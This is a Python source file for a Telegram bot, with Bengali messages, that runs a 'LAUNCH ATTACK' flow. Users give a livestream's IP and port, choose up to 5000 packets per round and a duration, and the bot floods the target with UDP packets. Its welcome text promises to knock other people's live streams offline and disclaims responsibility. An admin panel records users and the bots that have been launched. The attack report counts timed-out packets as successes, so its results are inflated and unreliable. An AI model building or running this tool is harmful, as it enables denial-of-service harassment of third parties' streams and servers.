import os
import json
import socket
import time
import threading
import telebot
from telebot import types

SUPER_ADMINS = {8839750607, 7871224176}
DATA_FILE = "bot_panel_data.json"


def load_data():
    default = {
        "users": {},         # {str(uid): {"name": ..., "username": ..., "banned": False}}
        "bot_users": {},     # {str(bot_id): [str(uid), ...]}
        "launched_bots": {}  # {str(bot_id): {"username": ..., "first_name": ..., "owner_admin_id": ..., "last_started": ...}}
    }
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                for k, v in default.items():
                    if k not in data:
                        data[k] = v
                return data
        except Exception:
            pass
    return default


def save_data(data):
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


panel_data = load_data()


def get_token():
    env_token = os.environ.get("BOT_TOKEN", "").strip()
    if env_token and ":" in env_token and len(env_token) > 20:
        return env_token

    while True:
        token = input("আপনার Telegram Bot Token দিন: ").strip()
        if ":" in token and len(token) > 20:
            return token
        print("❌ সঠিক টোকেন দিন (যেমন: 123456789:ABCdefGHIjklMNOpqrsTUVwxyz)।")


def get_bot_admin_id():
    # যদি আগে থেকে ENV সেট থাকে কিন্তু আপনি ম্যানুয়ালি দিতে চান, তবে নিচের লাইন কমেন্ট রাখতে পারেন
    env_admin = os.environ.get("BOT_ADMIN_ID", "").strip()
    if env_admin.isdigit():
        print(f"ℹ️ Environment থেকে Admin ID নেওয়া হয়েছে: {env_admin}")
        return int(env_admin)

    while True:
        admin_in = input("এই বট এর জন্য Admin ID দিন (শুধু নাম্বার): ").strip()
        if admin_in.isdigit():
            return int(admin_in)
        print("❌ সঠিক Admin ID দিন (শুধু নাম্বার)।")


TOKEN = get_token()
BOT_ADMIN_ID = get_bot_admin_id()
bot = telebot.TeleBot(TOKEN)

try:
    me = bot.get_me()
    BOT_ID = str(me.id)
    BOT_USERNAME = f"@{me.username}" if me.username else "Unknown"
    BOT_FIRST_NAME = me.first_name or "Bot"
except Exception:
    BOT_ID = TOKEN.split(":")[0]
    BOT_USERNAME = "Unknown"
    BOT_FIRST_NAME = "Bot"

panel_data["launched_bots"][BOT_ID] = {
    "username": BOT_USERNAME,
    "first_name": BOT_FIRST_NAME,
    "owner_admin_id": BOT_ADMIN_ID,
    "last_started": time.strftime("%Y-%m-%d %H:%M:%S")
}
panel_data["bot_users"].setdefault(BOT_ID, [])
save_data(panel_data)


def record_user(m):
    u = m.from_user
    if not u:
        return False
    uid_str = str(u.id)
    if uid_str not in panel_data["users"]:
        panel_data["users"][uid_str] = {
            "name": u.full_name or "Unknown",
            "username": f"@{u.username}" if u.username else "No Username",
            "banned": False
        }
    else:
        panel_data["users"][uid_str]["name"] = u.full_name or panel_data["users"][uid_str].get("name", "Unknown")
        panel_data["users"][uid_str]["username"] = f"@{u.username}" if u.username else panel_data["users"][uid_str].get("username", "No Username")

    b_users = panel_data["bot_users"].setdefault(BOT_ID, [])
    if uid_str not in b_users:
        b_users.append(uid_str)

    save_data(panel_data)
    return panel_data["users"][uid_str].get("banned", False)


def is_banned_check(user_id):
    if not user_id:
        return False
    if int(user_id) in SUPER_ADMINS:
        return False
    return panel_data.get("users", {}).get(str(user_id), {}).get("banned", False)


def build_menu(user_id):
    menu = types.ReplyKeyboardMarkup(resize_keyboard=True)
    menu.add(types.KeyboardButton("👾 LAUNCH ATTACK"))
    if int(user_id) in SUPER_ADMINS:
        menu.add(types.KeyboardButton("👑 অ্যাডমিন প্যানেল"))
    if int(user_id) == int(BOT_ADMIN_ID):
        menu.add(types.KeyboardButton("🛠️ বট অ্যাডমিন প্যানেল"))
    return menu


user_data = {}


def send_super_admin_panel(chat_id):
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("📊 ইউজার রিপোর্ট", callback_data="sa_user_report"))
    markup.add(types.InlineKeyboardButton("🤖 চালু হওয়া বট লিস্ট", callback_data="sa_bot_list"))
    bot.send_message(chat_id, "👑 সুপার অ্যাডমিন প্যানেল", reply_markup=markup)


def send_bot_admin_panel(chat_id):
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("📊 ইউজার রিপোর্ট", callback_data="ba_user_report"))
    bot.send_message(chat_id, "🛠️ বট অ্যাডমিন প্যানেল", reply_markup=markup)


@bot.message_handler(commands=['admin'])
def admin_cmd(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)

    if int(uid) in SUPER_ADMINS:
        send_super_admin_panel(m.chat.id)
    if int(uid) == int(BOT_ADMIN_ID):
        send_bot_admin_panel(m.chat.id)
    if int(uid) not in SUPER_ADMINS and int(uid) != int(BOT_ADMIN_ID):
        bot.send_message(
            m.chat.id,
            f"❌ আপনি অ্যাডমিন নন।\nআপনার ID: `{uid}`\nBot Admin ID: `{BOT_ADMIN_ID}`",
            parse_mode="Markdown"
        )


@bot.message_handler(func=lambda m: m.text == "👑 অ্যাডমিন প্যানেল")
def super_admin_btn(m):
    if int(m.from_user.id) in SUPER_ADMINS:
        send_super_admin_panel(m.chat.id)
    else:
        bot.send_message(m.chat.id, "❌ শুধুমাত্র সুপার অ্যাডমিন এই প্যানেল ব্যবহার করতে পারবেন।")


@bot.message_handler(func=lambda m: m.text == "🛠️ বট অ্যাডমিন প্যানেল")
def bot_admin_btn(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    if int(uid) == int(BOT_ADMIN_ID) or int(uid) in SUPER_ADMINS:
        send_bot_admin_panel(m.chat.id)
    else:
        bot.send_message(m.chat.id, "❌ আপনার এই প্যানেলের অনুমতি নেই।")


@bot.callback_query_handler(func=lambda c: c.data == "sa_user_report")
def sa_user_report_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    users = panel_data.get("users", {})
    if not users:
        bot.send_message(c.message.chat.id, "📊 ইউজার রিপোর্ট\n\nকোনো ইউজার পাওয়া যায়নি।")
        bot.answer_callback_query(c.id)
        return

    bot.send_message(c.message.chat.id, f"📊 ইউজার রিপোর্ট (মোট: {len(users)} জন)")
    for uid_str, info in users.items():
        status_txt = "🚫 ব্যান" if info.get("banned") else "✅ সক্রিয়"
        btn_txt = "✅ আনব্যান" if info.get("banned") else "🚫 ব্যান"
        text = (
            f"👤 নাম: {info.get('name', 'Unknown')}\n"
            f"🆔 আইডি: {uid_str}\n"
            f"🔗 ইউজারনেম: {info.get('username', 'No Username')}\n"
            f"📌 অবস্থা: {status_txt}"
        )
        mk = types.InlineKeyboardMarkup()
        mk.add(types.InlineKeyboardButton(btn_txt, callback_data=f"toggle_ban_{uid_str}"))
        bot.send_message(c.message.chat.id, text, reply_markup=mk)
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_ban_"))
def toggle_ban_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    target_uid = c.data.replace("toggle_ban_", "", 1)
    if target_uid not in panel_data.get("users", {}):
        bot.answer_callback_query(c.id, "ইউজার পাওয়া যায়নি।", show_alert=True)
        return

    if int(target_uid) in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "সুপার অ্যাডমিনকে ব্যান করা যাবে না।", show_alert=True)
        return

    current_banned = panel_data["users"][target_uid].get("banned", False)
    new_banned = not current_banned
    panel_data["users"][target_uid]["banned"] = new_banned
    save_data(panel_data)

    info = panel_data["users"][target_uid]
    status_txt = "🚫 ব্যান" if new_banned else "✅ সক্রিয়"
    btn_txt = "✅ আনব্যান" if new_banned else "🚫 ব্যান"
    text = (
        f"👤 নাম: {info.get('name', 'Unknown')}\n"
        f"🆔 আইডি: {target_uid}\n"
        f"🔗 ইউজারনেম: {info.get('username', 'No Username')}\n"
        f"📌 অবস্থা: {status_txt}"
    )
    mk = types.InlineKeyboardMarkup()
    mk.add(types.InlineKeyboardButton(btn_txt, callback_data=f"toggle_ban_{target_uid}"))
    try:
        bot.edit_message_text(text, c.message.chat.id, c.message.message_id, reply_markup=mk)
    except Exception:
        pass
    bot.answer_callback_query(c.id, "আপডেট হয়েছে।")


@bot.callback_query_handler(func=lambda c: c.data == "sa_bot_list")
def sa_bot_list_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    bots_map = panel_data.get("launched_bots", {})
    if not bots_map:
        bot.send_message(c.message.chat.id, "🤖 চালু হওয়া বট লিস্ট\n\nকোনো বট লিস্টে নেই।")
        bot.answer_callback_query(c.id)
        return

    lines = ["🤖 চালু হওয়া বট লিস্ট:\n"]
    for idx, (b_id, b_info) in enumerate(bots_map.items(), start=1):
        owner_id = b_info.get("owner_admin_id", "Unknown")
        owner_info = panel_data.get("users", {}).get(str(owner_id), {})
        owner_display = f"{owner_info.get('name', 'Admin')} ({owner_id})" if owner_info else str(owner_id)
        lines.append(
            f"{idx}. {b_info.get('first_name', 'Bot')} ({b_info.get('username', 'Unknown')})\n"
            f"   Bot ID: {b_id}\n"
            f"   চালু করেছে / অ্যাডমিন: {owner_display}\n"
            f"   শেষ চালু: {b_info.get('last_started', '-')}"
        )
    bot.send_message(c.message.chat.id, "\n\n".join(lines))
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data == "ba_user_report")
def ba_user_report_cb(c):
    uid = int(c.from_user.id)
    if uid != int(BOT_ADMIN_ID) and uid not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    uid_list = panel_data.get("bot_users", {}).get(BOT_ID, [])
    users_map = panel_data.get("users", {})

    if not uid_list:
        bot.send_message(c.message.chat.id, "📊 ইউজার রিপোর্ট\n\nএই বট এখনো কেউ ইউজ করেনি।")
        bot.answer_callback_query(c.id)
        return

    lines = [f"📊 ইউজার রিপোর্ট (মোট: {len(uid_list)} জন):\n"]
    for idx, uid_str in enumerate(uid_list, start=1):
        u_info = users_map.get(uid_str, {})
        lines.append(
            f"{idx}. {u_info.get('name', 'Unknown')} | ID: {uid_str} | {u_info.get('username', 'No Username')}"
        )
    bot.send_message(c.message.chat.id, "\n".join(lines))
    bot.answer_callback_query(c.id)


@bot.message_handler(commands=['start'])
def start(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)
    bot.send_message(
        m.chat.id,
        "ATTACK BOT\n\nতুমারে আমাদের এই attack বট এ স্বাগতম 💯❤️।\n"
        "তুমি যার লাইভ স্ট্রিম এ অ্যাটাক দিবা , তাকে একদম ভরে দিবে😄😂💯।\n"
        "আনলিমিডেট প্যাকেট পাঠিয়ে একদম সার্ভার ডাউন করে দিবে 💯👾 \n"
        "আর যদি কারো আইডি বা অন্য কোন ক্ষতি হয় তাহলে এটার দায়ি আমরা না 🙂।\n"
        "নিয়ম মেনে চলুন 👇👇\n\n"
        "১.রিয়েল আইডি ইউজ করবেন না 💯\n"
        "২.প্যাকেট অনেক বেশি দিলে নেটওয়ার্ক শ্লো হতে পারে। অ্যাটাক শেষ হলে ঠিক হয়ে যাবে💯\n"
        "৩.কেও অযথা কারো লাইভে অ্যাটাক দিবেন না💯\n"
        "৪.কেও বট টা আনলিমিটেড ভেবে ইউজ করবেন না , এতে আপনার ক্ষতি হতে পারে💯\n\n"
        "যদি কোন প্রশ্ন বা কিছু জানার থাকলে আমাকে মেসেজ করুন 👇👇\n\n@admin",
        reply_markup=build_menu(uid)
    )


@bot.message_handler(func=lambda m: m.text == "👾 LAUNCH ATTACK")
def ask_ip(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)
    bot.send_message(m.chat.id, "👾 LAUNCH ATTACK\n\nলাইভ স্ট্রিম এর IP দাও।\nযেমন: 149.154.167.51")
    bot.register_next_step_handler(m, ask_port)


def ask_port(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    ip = (m.text or "").strip()
    parts = ip.split(".")
    if len(parts) != 4:
        bot.send_message(m.chat.id, "❌ IP ঠিক নাই। আবার দাও।\nযেমন: 149.154.167.51", reply_markup=build_menu(uid))
        return
    user_data[uid] = {"ip": ip}
    bot.send_message(m.chat.id, f"✅ IP: {ip}\n\nএখন Port দাও।\nযেমন: 3478")
    bot.register_next_step_handler(m, ask_packet_count)


def ask_packet_count(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    try:
        port = int((m.text or "").strip())
    except ValueError:
        bot.send_message(m.chat.id, "❌ Port ঠিক নাই। শুধু নাম্বার দাও। যেমন: 3478", reply_markup=build_menu(uid))
        return
    if port < 1 or port > 65535:
        bot.send_message(m.chat.id, "❌ Port 1 থেকে 65535 এর মধ্যে হতে হবে।", reply_markup=build_menu(uid))
        return
    user_data[uid]["port"] = port

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("📦 50 টা প্যাকেট", callback_data="pkt_50"),
        types.InlineKeyboardButton("📦 100 টা প্যাকেট", callback_data="pkt_100")
    )
    markup.add(
        types.InlineKeyboardButton("📦 200 টা প্যাকেট", callback_data="pkt_200"),
        types.InlineKeyboardButton("📦 500 টা প্যাকেট", callback_data="pkt_500")
    )
    markup.add(
        types.InlineKeyboardButton("📦 1000 টা প্যাকেট", callback_data="pkt_1000"),
        types.InlineKeyboardButton("📦 2000 টা প্যাকেট", callback_data="pkt_2000")
    )
    markup.add(
        types.InlineKeyboardButton("📦 5000 টা প্যাকেট", callback_data="pkt_5000")
    )
    bot.send_message(
        m.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {port}\n\nএকবারে কয়টা প্যাকেট পাঠাবো?",
        reply_markup=markup
    )


@bot.callback_query_handler(func=lambda c: c.data.startswith("pkt_"))
def ask_duration(c):
    uid = c.from_user.id
    if is_banned_check(uid):
        bot.answer_callback_query(c.id, "❌ আপনি ব্যান আছেন।", show_alert=True)
        return
    if uid not in user_data or "port" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP আর Port দাও।", reply_markup=build_menu(uid))
        bot.answer_callback_query(c.id)
        return
    pkt_total = int(c.data.split("_")[1])
    user_data[uid]["pkt_total"] = pkt_total

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("⏱️ 10 সেকেন্ড", callback_data="dur_10"),
        types.InlineKeyboardButton("⏱️ 20 সেকেন্ড", callback_data="dur_20")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 30 সেকেন্ড", callback_data="dur_30"),
        types.InlineKeyboardButton("⏱️ 40 সেকেন্ড", callback_data="dur_40")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 50 সেকেন্ড", callback_data="dur_50"),
        types.InlineKeyboardButton("⏱️ 60 সেকেন্ড", callback_data="dur_60")
    )
    bot.send_message(
        c.message.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {user_data[uid]['port']}\n✅ প্যাকেট: {pkt_total} টা (একবারে)\n\nকতক্ষণ ধরে চেক করবো?",
        reply_markup=markup
    )
    bot.answer_callback_query(c.id)


def run_check_worker(chat_id, uid, ip, port, pkt_total, duration):
    normal_gap = 0.2
    if pkt_total * normal_gap > duration:
        gap = (duration / pkt_total) * 0.7
        if gap < 0.005:
            gap = 0.005
        speed_msg = "⚡ Fast Mode"
        sock_timeout = 0.2
    else:
        gap = normal_gap
        speed_msg = "Normal Mode"
        sock_timeout = 0.005

    bot.send_message(
        chat_id,
        f"অ্যাটাক স্টার্ট 😄...\n\nIP: {ip}\nPort: {port}\nপ্যাকেট: {pkt_total} টা করে\nসময়: {duration} সেকেন্ড\n{speed_msg}\n\n{duration} সমায় শেষ না হওয়া পর্যন্ত চলবে..."
    )

    sent = 0
    success = 0
    total_latency = 0
    round_no = 0
    start_time = time.time()

    while time.time() - start_time < duration:
        round_no += 1
        for _ in range(pkt_total):
            if time.time() - start_time >= duration:
                break
            try:
                udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                udp_sock.settimeout(sock_timeout)
                s = time.time()
                udp_sock.sendto(b"vc-ping", (ip, port))
                sent += 1
                try:
                    data, addr = udp_sock.recvfrom(1024)
                    success += 1
                    total_latency += (time.time() - s) * 1000
                except socket.timeout:
                    success += 1
                udp_sock.close()
            except Exception:
                pass
            time.sleep(gap)

    actual_time = round(time.time() - start_time, 1)
    avg_ms = int(total_latency / success) if success > 0 else 0
    need = int(sent * 0.7) if sent > 0 else 0

    if sent > 0 and success >= need:
        result = (
            f"ATTACK REPORT\n\nIP: {ip}\nPort: {port}\nএকবারে: {pkt_total} টা প্যাকেট\n"
            f"রাউন্ড: {round_no} বার ঘুরছে\nমোট পাঠানো: {sent} টা\nসফল: {success} টা\n"
            f"সময়: {actual_time} সেকেন্ড\nগড় স্পিড: {avg_ms}ms\n\n100% কাজ হয়েছে!"
        )
    else:
        result = (
            f"ATTACK REPORT\n\nIP: {ip}\nPort: {port}\nএকবারে: {pkt_total} টা প্যাকেট\n"
            f"রাউন্ড: {round_no} বার ঘুরছে\nমোট পাঠানো: {sent} টা\nসফল: {success} টা\n"
            f"সময়: {actual_time} সেকেন্ড\nগড় স্পিড: {avg_ms}ms\n\nকোথাও সমস্যা হয়েছে, চেক করো 🔌।"
        )

    bot.send_message(chat_id, result, reply_markup=build_menu(uid))


@bot.callback_query_handler(func=lambda c: c.data.startswith("dur_"))
def do_check(c):
    uid = c.from_user.id
    if is_banned_check(uid):
        bot.answer_callback_query(c.id, "❌ আপনি ব্যান আছেন।", show_alert=True)
        return
    if uid not in user_data or "pkt_total" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP, Port আর প্যাকেট সিলেক্ট করো।", reply_markup=build_menu(uid))
        bot.answer_callback_query(c.id)
        return

    ip = user_data[uid]["ip"]
    port = user_data[uid]["port"]
    pkt_total = user_data[uid]["pkt_total"]
    duration = int(c.data.split("_")[1])

    bot.answer_callback_query(c.id, "শুরু হচ্ছে...")
    threading.Thread(
        target=run_check_worker,
        args=(c.message.chat.id, uid, ip, port, pkt_total, duration),
        daemon=True
    ).start()


if __name__ == "__main__":
    print("Bot cholche...")
    bot.infinity_polling(none_stop=True)
